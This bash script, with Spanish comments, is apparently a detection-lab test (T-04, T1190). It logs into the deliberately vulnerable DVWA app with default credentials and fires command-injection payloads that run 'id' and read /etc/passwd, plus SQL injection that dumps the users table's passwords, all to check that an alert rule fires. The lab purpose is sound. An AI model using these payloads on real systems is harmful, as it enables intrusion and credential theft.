#!/usr/bin/env bash
# T-04 (T1190): explotación de DVWA con sesión autenticada y security=low.
# RECONSTRUIDO (docs/bitacora.md:967-968 da la descripción, no el script; el
# login CSRF reutiliza el patrón ya verificado en el runbook, "Víctima Linux
# y DVWA"). Validar que dispara 100104 antes de dar por buena la reconstrucción.
set -euo pipefail
source /vagrant-attacks/lib.sh
OBJETIVO="${1:?uso: T-04.sh <ip-victima>}"
guardar_destino "$OBJETIVO"

J=$(mktemp)
trap 'rm -f "$J"' EXIT
BASE="http://$OBJETIVO"

T=$(curl -s -c "$J" -b "$J" "$BASE/login.php" | sed -n 's/.*user_token. value=.\([0-9a-f]*\).*/\1/p')
curl -s -c "$J" -b "$J" -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$T" "$BASE/login.php"
curl -s -c "$J" -b "$J" -o /dev/null -d "security=low&seclev_submit=Submit" "$BASE/security.php"

echo "t_attack=$(date -u -Is)"
T=$(curl -s -c "$J" -b "$J" "$BASE/vulnerabilities/exec/" | sed -n 's/.*user_token. value=.\([0-9a-f]*\).*/\1/p')
curl -s -c "$J" -b "$J" -o /dev/null --data-urlencode "ip=127.0.0.1;id" -d "Submit=Submit&user_token=$T" "$BASE/vulnerabilities/exec/"
T=$(curl -s -c "$J" -b "$J" "$BASE/vulnerabilities/exec/" | sed -n 's/.*user_token. value=.\([0-9a-f]*\).*/\1/p')
curl -s -c "$J" -b "$J" -o /dev/null --data-urlencode "ip=127.0.0.1;cat /etc/passwd" -d "Submit=Submit&user_token=$T" "$BASE/vulnerabilities/exec/"
curl -s -c "$J" -b "$J" -o /dev/null "$BASE/vulnerabilities/sqli/?id=1%27+OR+1%3D1--+-&Submit=Submit"
curl -s -c "$J" -b "$J" -o /dev/null "$BASE/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user%2Cpassword+FROM+users--+-&Submit=Submit"
echo "fin=$(date -u -Is)"
